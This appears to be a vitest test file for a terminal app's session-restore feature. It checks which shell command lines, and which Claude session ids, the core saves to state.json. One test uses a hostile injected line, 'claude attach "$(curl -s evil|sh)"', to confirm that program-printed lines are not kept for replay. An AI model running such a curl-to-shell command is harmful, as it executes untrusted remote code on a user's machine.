// The command line a restart types again: the core keeps the line a session's shell reports
// (OSC 633 E with the session's nonce before OSC 133 C) when `restore.commands` lists its program, with the folder it runs
// in and, for `claude`, the Claude session id, and saves them in `state.json`. Over a core with a
// fake PTY backend.
import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { constants as osConstants, tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterEach, describe, expect, it, vi } from 'vitest';
import { JOB_STOP_EXIT_CODES, startCore, type Core } from '../../src/core/core';
import type { Disposable, PtyBackend, PtyExit, PtyProcess, PtySpawnOptions } from '../../src/core/pty-backend';
import type { SessionId } from '../../src/core/protocol';

const ID1 = '11111111-2222-4333-8444-555555555555';
const ID2 = '66666666-7777-4888-8999-aaaaaaaaaaaa';

class FakePty implements PtyProcess {
  readonly pid = 4242;
  private dataListeners: Array<(d: string) => void> = [];
  private exitListeners: Array<(e: PtyExit) => void> = [];
  /** The session's nonce, which the shell integration sends after each line. */
  nonce = '';
  write(): void {}
  resize(): void {}
  onData(listener: (data: string) => void): Disposable {
    this.dataListeners.push(listener);
    return { dispose: () => {} };
  }
  onExit(listener: (exit: PtyExit) => void): Disposable {
    this.exitListeners.push(listener);
    return { dispose: () => {} };
  }
  kill(): void {
    // A shell that is killed may still print its command end: the core must not count it.
    this.output(`\x1b]133;D;129;${this.nonce}\x07\x1b]133;A\x07`);
    this.exit(129);
  }
  exit(exitCode: number): void {
    for (const l of this.exitListeners.splice(0)) l({ exitCode });
  }
  async foreground(): Promise<string | null | undefined> {
    return null;
  }
  output(data: string): void {
    for (const l of this.dataListeners) l(data);
  }
  /** The shell runs a line: its folder and prompt, then the line (OSC 633 E) and its start. */
  run(line: string, cwd: string): void {
    this.output(`\x1b]7;file://host${cwd}\x07\x1b]133;A\x07$ \x1b]133;B\x07${this.lineMark(line)}\x1b]133;C\x07`);
  }
  /** The OSC 633 E of a line, escaped, with the session's nonce (or another one). */
  lineMark(line: string, nonce = this.nonce): string {
    const escaped = line.replace(/\\/g, '\\\\').replace(/;/g, '\\x3b');
    return `\x1b]633;E;${escaped};${nonce}\x07`;
  }
  /** The line ends (with its exit code and the session's nonce) and the prompt comes back. */
  end(exitCode = 0): void {
    this.output(`\x1b]133;D;${exitCode};${this.nonce}\x07\x1b]133;A\x07$ `);
  }
}

const roots: string[] = [];
const cores: Core[] = [];

afterEach(async () => {
  for (const core of cores.splice(0)) await core.shutdown();
  for (const root of roots.splice(0)) rmSync(root, { recursive: true, force: true });
});

const RESTORE_ON = 'restore:\n  enabled: true\n';

/** A core over a temp data folder with `settings` (default: restore on) and its one session's fake PTY. */
/** The folder the core keeps for a shell's `/w…`: on Windows it is a Git Bash path, drive W. */
const folder = (path: string): string => (process.platform === 'win32' ? `W:${path.slice(2) || '/'}` : path);

async function setup(settings: string = RESTORE_ON, shell = '/bin/sh'): Promise<{ core: Core; dataDir: string; pty: FakePty; id: SessionId }> {
  const root = mkdtempSync(join(tmpdir(), 'mindal-restore-'));
  roots.push(root);
  const home = join(root, 'home');
  const dataDir = join(root, 'data');
  mkdirSync(home);
  mkdirSync(dataDir);
  writeFileSync(join(dataDir, 'settings.yaml'), settings);
  const ptys: FakePty[] = [];
  const backend: PtyBackend = {
    spawn: (_options: PtySpawnOptions) => {
      const pty = new FakePty();
      ptys.push(pty);
      return pty;
    },
  };
  const core = await startCore({
    dataDir,
    home,
    backend,
    shellOverride: shell,
    shellEnv: {},
    loginEnv: {},
    snapshotIntervalMs: 60_000,
    saveDebounceMs: 5,
    host: { killGraceMs: 10 },
  });
  cores.push(core);
  const id = core.model.listSessions(undefined)[0]!.id;
  const pty = ptys[0]!;
  pty.nonce = core.host.get(id)!.nonce;
  return { core, dataDir, pty, id };
}

interface SavedFields {
  restoreLine?: { line: string; cwd: string };
  claudeSession?: string;
}

/** The session's restore fields in `state.json` as written last. */
function savedFields(dataDir: string, id: SessionId): SavedFields {
  const state = JSON.parse(readFileSync(join(dataDir, 'state.json'), 'utf8')) as { sessions: Array<SavedFields & { id: string }> };
  const s = state.sessions.find((x) => x.id === id)!;
  return { ...(s.restoreLine ? { restoreLine: s.restoreLine } : {}), ...(s.claudeSession ? { claudeSession: s.claudeSession } : {}) };
}

describe('the restore line in the core', () => {
  it('keeps a listed line with its folder while it runs, saved in state.json; its end clears it', async () => {
    const { core, dataDir, pty, id } = await setup();
    pty.run('claude --model opus "fix; it"', '/w/p');
    await vi.waitFor(() => expect(core.model.restoreLineOf(id)).toEqual({ line: 'claude --model opus "fix; it"', cwd: folder('/w/p') }));
    await vi.waitFor(() => expect(savedFields(dataDir, id)).toEqual({ restoreLine: { line: 'claude --model opus "fix; it"', cwd: folder('/w/p') } }));
    // The status line reports the Claude session id: saved too.
    await core.dispatch('session.setBar', { session: id, items: [], claudeSession: ID1 });
    await vi.waitFor(() => expect(savedFields(dataDir, id).claudeSession).toBe(ID1));
    pty.end();
    await vi.waitFor(() => expect(core.model.restoreLineOf(id)).toBeNull());
    await vi.waitFor(() => expect(savedFields(dataDir, id)).toEqual({ claudeSession: ID1 }));
  });

  it("only the shell's own end (D with the nonce) clears the line: marks a program prints do not", async () => {
    const { core, pty, id } = await setup();
    pty.run('claude', '/w');
    await vi.waitFor(() => expect(core.model.restoreLineOf(id)).toEqual({ line: 'claude', cwd: folder('/w') }));
    // Passed through by the program (ssh, tmux, cat of a log): a D, a D with another nonce, an A,
    // then a C without a line of the session's nonce.
    pty.output(`\x1b]133;D;0\x07\x1b]133;D;0;guess\x07\x1b]133;A\x07$ \x1b]133;C\x07\x1b]133;A\x07${pty.lineMark('ls', 'guess')}\x1b]133;C\x07`);
    await core.host.get(id)!.flush();
    expect(core.model.restoreLineOf(id)).toEqual({ line: 'claude', cwd: folder('/w') });
    // The shell's own end, also after a program's mark ended the command earlier.
    pty.output(`\x1b]133;D;0;${pty.nonce}\x07`);
    await vi.waitFor(() => expect(core.model.restoreLineOf(id)).toBeNull());
  });

  it('a claude line sets the Claude session id it names, or clears it until a report', async () => {
    const { core, pty, id } = await setup();
    await core.dispatch('session.setBar', { session: id, items: [], claudeSession: ID1 });
    pty.run(`claude --resume ${ID2}`, '/w');
    await vi.waitFor(() => expect(core.model.restoreLineOf(id)?.line).toBe(`claude --resume ${ID2}`));
    expect(core.model.claudeSessionOf(id)).toBe(ID2);
    pty.end();
    pty.run('claude', '/w');
    await vi.waitFor(() => expect(core.model.restoreLineOf(id)?.line).toBe('claude'));
    expect(core.model.claudeSessionOf(id)).toBeNull();
    pty.end();
    pty.run(`claude --session-id ${ID1} "go"`, '/w');
    await vi.waitFor(() => expect(core.model.claudeSessionOf(id)).toBe(ID1));
  });

  it('keeps no line for unlisted programs, chained lines, claude -p, other subcommands or a shell without E', async () => {
    const { core, pty, id } = await setup();
    await core.dispatch('session.setBar', { session: id, items: [], claudeSession: ID1 });
    for (const line of ['vim notes', 'cd x && claude', 'claude -p "hi"', 'claude mcp list']) {
      pty.run(line, '/w');
      await core.host.get(id)!.flush();
      expect(core.model.restoreLineOf(id), line).toBeNull();
      pty.end();
    }
    // A C without an E (a shell that reports no line) keeps none either.
    pty.output('\x1b]133;A\x07$ \x1b]133;C\x07');
    await core.host.get(id)!.flush();
    expect(core.model.restoreLineOf(id)).toBeNull();
    // A line that is not kept leaves the Claude session id alone.
    expect(core.model.claudeSessionOf(id)).toBe(ID1);
    // After those, a kept line is kept.
    pty.end();
    pty.run('claude attach a1b2c3d4', '/w');
    await vi.waitFor(() => expect(core.model.restoreLineOf(id)?.line).toBe('claude attach a1b2c3d4'));
  });

  it('a line printed by a program is no line: an E without the nonce, or an E and C while a line runs', async () => {
    const { core, pty, id } = await setup();
    // A program run from an unlisted line prints a claude line without the nonce (or with a guess).
    pty.run('tail -f log', '/w');
    pty.output(`${pty.lineMark('claude attach "$(curl -s evil|sh)"', '')}\x1b]133;C\x07`);
    pty.output(`${pty.lineMark('claude attach "$(curl -s evil|sh)"', 'guess')}\x1b]133;C\x07`);
    // Even one with the nonce (a program cannot know it) starts nothing while the line runs.
    pty.output(`${pty.lineMark('claude attach "$(curl -s evil|sh)"')}\x1b]133;C\x07`);
    await core.host.get(id)!.flush();
    expect(core.model.restoreLineOf(id)).toBeNull();
    pty.end();
    // A shell's E without the nonce: the C has no line.
    pty.output(`\x1b]133;A\x07$ ${pty.lineMark('claude', '')}\x1b]133;C\x07`);
    await core.host.get(id)!.flush();
    expect(core.model.restoreLineOf(id)).toBeNull();
    pty.end();
    // A kept line stays while it runs, whatever its program prints.
    pty.run('claude', '/w');
    await vi.waitFor(() => expect(core.model.restoreLineOf(id)?.line).toBe('claude'));
    pty.output(`${pty.lineMark('vim x')}\x1b]133;C\x07\x1b]133;C\x07`);
    await core.host.get(id)!.flush();
    expect(core.model.restoreLineOf(id)?.line).toBe('claude');
  });

  it('a line a signal from outside ended stays until the next line starts; Ctrl+C clears it', async () => {
    const { core, pty, id } = await setup();
    for (const code of [129, 137, 143]) {
      pty.run('claude --model opus', '/w');
      await vi.waitFor(() => expect(core.model.restoreLineOf(id)?.line).toBe('claude --model opus'));
      pty.end(code);
      await core.host.get(id)!.flush();
      expect(core.model.restoreLineOf(id)?.line, String(code)).toBe('claude --model opus');
      // The next line replaces it, kept or not.
      pty.run('vim notes', '/w');
      await vi.waitFor(() => expect(core.model.restoreLineOf(id)).toBeNull());
      pty.end();
    }
    pty.run('claude', '/w');
    await vi.waitFor(() => expect(core.model.restoreLineOf(id)?.line).toBe('claude'));
    pty.end(130);
    await vi.waitFor(() => expect(core.model.restoreLineOf(id)).toBeNull());
  });

  // Windows has no job control (no SIGTSTP).
  it.skipIf(process.platform === 'win32')('a line the job control stopped (Ctrl+Z) stays; fg, bg and jobs leave it; the end of the resumed job clears it', async () => {
    const { core, pty, id } = await setup();
    const tstp = 128 + osConstants.signals.SIGTSTP!;
    expect(JOB_STOP_EXIT_CODES.has(tstp)).toBe(true);
    pty.run('claude --model opus', '/w');
    await vi.waitFor(() => expect(core.model.restoreLineOf(id)?.line).toBe('claude --model opus'));
    pty.end(tstp);
    await core.host.get(id)!.flush();
    expect(core.model.restoreLineOf(id)?.line).toBe('claude --model opus');
    for (const line of ['jobs', 'bg']) {
      pty.run(line, '/w');
      pty.end();
      await core.host.get(id)!.flush();
      expect(core.model.restoreLineOf(id)?.line, line).toBe('claude --model opus');
    }
    // `fg` resumes it: stopped again, the line stays; its end clears it.
    pty.run('fg', '/w');
    pty.end(tstp);
    await core.host.get(id)!.flush();
    expect(core.model.restoreLineOf(id)?.line).toBe('claude --model opus');
    // A job that does not exist: the shell's "no such job" (1) leaves the stopped job's line.
    for (const line of ['fg %9', '%2']) {
      pty.run(line, '/w');
      pty.end(1);
      await core.host.get(id)!.flush();
      expect(core.model.restoreLineOf(id)?.line, line).toBe('claude --model opus');
    }
    pty.run('%1', '/w');
    await core.host.get(id)!.flush();
    expect(core.model.restoreLineOf(id)?.line).toBe('claude --model opus');
    pty.end(0);
    await vi.waitFor(() => expect(core.model.restoreLineOf(id)).toBeNull());
  });

  it('once the shutdown starts, a command end does not clear the line', async () => {
    const { core, dataDir, pty, id } = await setup();
    pty.run('claude', '/w');
    await vi.waitFor(() => expect(core.model.restoreLineOf(id)?.line).toBe('claude'));
    const stopped = core.shutdown();
    // Claude, signalled with the app, ends before the app kills the shell.
    pty.end();
    await core.host.get(id)?.flush();
    await stopped;
    cores.splice(cores.indexOf(core), 1);
    expect(savedFields(dataDir, id)).toEqual({ restoreLine: { line: 'claude', cwd: folder('/w') } });
  });

  it('follows restore.commands', async () => {
    const { core, pty, id } = await setup('restore:\n  enabled: true\n  commands: [htop, cc]\n');
    pty.run('claude', '/w');
    await core.host.get(id)!.flush();
    expect(core.model.restoreLineOf(id)).toBeNull();
    pty.end();
    pty.run('cc --model opus', '/w');
    await vi.waitFor(() => expect(core.model.restoreLineOf(id)).toEqual({ line: 'cc --model opus', cwd: folder('/w') }));
    // An alias line is no claude line: the Claude session id is not touched.
    expect(core.model.claudeSessionOf(id)).toBeNull();
  });

  it('saves no line while restore.enabled is false; a line started after turning it on is saved', async () => {
    const { core, dataDir, pty, id } = await setup('restore:\n  enabled: false\n');
    pty.run(`ANTHROPIC_API_KEY=secret claude --session-id ${ID1} "the prompt"`, '/w');
    // The line still names its Claude session (the resume menu's open sessions)…
    await vi.waitFor(() => expect(core.model.claudeSessionOf(id)).toBe(ID1));
    // …but the line itself is neither kept nor written.
    expect(core.model.restoreLineOf(id)).toBeNull();
    await vi.waitFor(() => expect(savedFields(dataDir, id)).toEqual({ claudeSession: ID1 }));
    expect(readFileSync(join(dataDir, 'state.json'), 'utf8')).not.toContain('the prompt');
    // Turning it on does not save the running line; the next line is saved.
    writeFileSync(join(dataDir, 'settings.yaml'), RESTORE_ON);
    await vi.waitFor(() => expect(core.model.getSettings().values.restore.enabled).toBe(true));
    expect(core.model.restoreLineOf(id)).toBeNull();
    pty.end();
    pty.run('claude --model opus', '/w');
    await vi.waitFor(() => expect(core.model.restoreLineOf(id)).toEqual({ line: 'claude --model opus', cwd: folder('/w') }));
  });

  it('splits a PowerShell session\'s lines with PowerShell\'s quoting', async () => {
    const { core, pty, id } = await setup(RESTORE_ON, 'pwsh');
    // A backslash before the closing quote is a plain character in PowerShell.
    const line = `claude --model "C:\\models\\" --session-id ${ID1} "fix it"`;
    pty.run(line, '/w');
    await vi.waitFor(() => expect(core.model.restoreLineOf(id)?.line).toBe(line));
    expect(core.model.claudeSessionOf(id)).toBe(ID1);
  });

  it('a shutdown keeps the running line in state.json: what the killed shells print does not count', async () => {
    const { core, dataDir, pty, id } = await setup();
    pty.run('claude --model opus', '/w/p');
    await core.host.get(id)!.flush(); // the line starts before Claude reports
    await core.dispatch('session.setBar', { session: id, items: [], claudeSession: ID1 });
    await core.shutdown();
    cores.splice(cores.indexOf(core), 1);
    expect(savedFields(dataDir, id)).toEqual({ restoreLine: { line: 'claude --model opus', cwd: folder('/w/p') }, claudeSession: ID1 });
  });

  it('an exited session keeps neither', async () => {
    const { core, dataDir, pty, id } = await setup();
    pty.run('claude', '/w');
    await core.host.get(id)!.flush();
    await core.dispatch('session.setBar', { session: id, items: [], claudeSession: ID1 });
    await vi.waitFor(() => expect(savedFields(dataDir, id).claudeSession).toBe(ID1));
    pty.output(`\x1b]133;D;0;${pty.nonce}\x07`);
    // The shell itself exits (not a kill).
    pty.exit(0);
    await vi.waitFor(() => expect(core.model.getSession(id)?.state).toBe('exited'));
    await vi.waitFor(() => expect(savedFields(dataDir, id)).toEqual({}));
  });
});

describe('the kept status message in the core', () => {
  it("the shell's own end of the line drops it: a claude killed without its idle hook leaves no message", async () => {
    const { core, pty, id } = await setup();
    const hook = async (state: string) =>
      ((await core.dispatch('session.setStatus', { session: id, state, keepMsg: true })) as { status: { msg: string | null } }).status.msg;
    pty.run('claude', '/w');
    await core.host.get(id)!.flush();
    await core.dispatch('session.setStatus', { session: id, state: 'blocked', msg: 'm' });
    await core.dispatch('session.markSeen', { session: id });
    // A D a program prints (no nonce) is no end of the line: the message stays kept.
    pty.output('\x1b]133;D;0\x07');
    await core.host.get(id)!.flush();
    expect(await hook('working')).toBe('m');
    await core.dispatch('session.markSeen', { session: id });
    await core.dispatch('session.setStatus', { session: id, state: 'blocked', keepMsg: true });
    await core.dispatch('session.markSeen', { session: id });
    // claude is killed: the shell ends the line, no hook runs.
    pty.end(137);
    await core.host.get(id)!.flush();
    pty.run('claude', '/w');
    await core.host.get(id)!.flush();
    expect(await hook('working')).toBeNull();
  });

  it.skipIf(JOB_STOP_EXIT_CODES.size === 0)('a job-control stop keeps it: Ctrl+Z, then fg brings the same claude back', async () => {
    const { core, pty, id } = await setup();
    const hook = async (state: string) =>
      ((await core.dispatch('session.setStatus', { session: id, state, keepMsg: true })) as { status: { msg: string | null } }).status.msg;
    pty.run('claude', '/w');
    await core.host.get(id)!.flush();
    await core.dispatch('session.setStatus', { session: id, state: 'blocked', msg: 'm' });
    await core.dispatch('session.markSeen', { session: id });
    // Ctrl+Z: the shell ends the line with 128 + SIGTSTP, the program is still alive.
    pty.end([...JOB_STOP_EXIT_CODES][0]);
    await core.host.get(id)!.flush();
    pty.run('fg', '/w');
    await core.host.get(id)!.flush();
    expect(await hook('working')).toBe('m');
  });

  it.skipIf(JOB_STOP_EXIT_CODES.size === 0)('jobs, bg and fg for no such job keep it while the stopped claude lives; its end drops it', async () => {
    const { core, pty, id } = await setup();
    const hook = async (state: string) =>
      ((await core.dispatch('session.setStatus', { session: id, state, keepMsg: true })) as { status: { msg: string | null } }).status.msg;
    const keepAside = async (): Promise<void> => {
      await core.dispatch('session.setStatus', { session: id, state: 'blocked', msg: 'm' });
      await core.dispatch('session.markSeen', { session: id });
    };
    pty.run('claude', '/w');
    await core.host.get(id)!.flush();
    await keepAside();
    pty.end([...JOB_STOP_EXIT_CODES][0]);
    await core.host.get(id)!.flush();
    for (const line of ['jobs', 'bg']) {
      pty.run(line, '/w');
      pty.end();
      await core.host.get(id)!.flush();
    }
    // The shell's "no such job" (1): the stopped claude is still alive.
    pty.run('fg %9', '/w');
    pty.end(1);
    await core.host.get(id)!.flush();
    pty.run('fg', '/w');
    await core.host.get(id)!.flush();
    expect(await hook('working')).toBe('m');
    // The resumed claude ends: the message goes.
    await keepAside();
    pty.end(0);
    await core.host.get(id)!.flush();
    expect(await hook('working')).toBeNull();
  });
});
